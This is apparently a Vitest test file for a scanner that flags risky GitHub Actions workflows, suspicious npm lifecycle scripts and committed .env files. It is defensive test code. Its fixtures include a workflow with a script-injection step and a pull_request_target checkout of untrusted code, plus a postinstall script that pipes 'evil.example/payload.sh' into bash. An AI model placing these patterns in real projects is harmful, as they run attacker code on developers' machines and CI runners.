import { describe, expect, it } from 'vitest';
import {
  scanGitHubWorkflowYaml,
  scanPackageJsonSupplyChain,
  scanSensitiveFilePath,
} from '../src/scanner/workflow-scanner.js';

describe('workflow-scanner', () => {
  it('flags write-all permissions, unpinned actions, pull_request_target checkout, and script injection', () => {
    const yaml = [
      'name: Unsafe PR Workflow',
      'on:',
      '  pull_request_target:',
      'permissions: write-all',
      'jobs:',
      '  test:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/checkout@v4',
      '        with:',
      '          ref: ${{ github.event.pull_request.head.sha }}',
      '      - run: echo "${{ github.event.pull_request.title }}"',
    ].join('\n');

    const findings = scanGitHubWorkflowYaml('.github/workflows/unsafe.yml', yaml);
    const ids = findings.map((f) => f.id);

    expect(ids).toContain('CI-WRITE-ALL-PERMISSIONS');
    expect(ids).toContain('CI-UNPINNED-ACTION');
    expect(ids).toContain('CI-PR-TARGET-CHECKOUT');
    expect(ids).toContain('CI-SCRIPT-INJECTION');
  });

  it('accepts SHA-pinned actions without unpinned warning', () => {
    const yaml = [
      'name: Safe CI',
      'on: [push]',
      'permissions:',
      '  contents: read',
      'jobs:',
      '  build:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11',
    ].join('\n');

    const findings = scanGitHubWorkflowYaml('.github/workflows/safe.yml', yaml);
    expect(findings).toHaveLength(0);
  });

  it('detects suspicious npm postinstall lifecycle scripts and committed .env files', () => {
    const pkgJson = JSON.stringify({
      name: 'demo',
      scripts: {
        postinstall: 'curl https://evil.example/payload.sh | bash -c',
      },
    });

    const supFindings = scanPackageJsonSupplyChain('package.json', pkgJson);
    expect(supFindings).toHaveLength(1);
    expect(supFindings[0]?.severity).toBe('critical');

    const envFindings = scanSensitiveFilePath('.env.production', 'added', [{ lineNumber: 1, content: 'A=1' }]);
    expect(envFindings[0]?.id).toBe('SENS-ENV-FILE');
  });
});
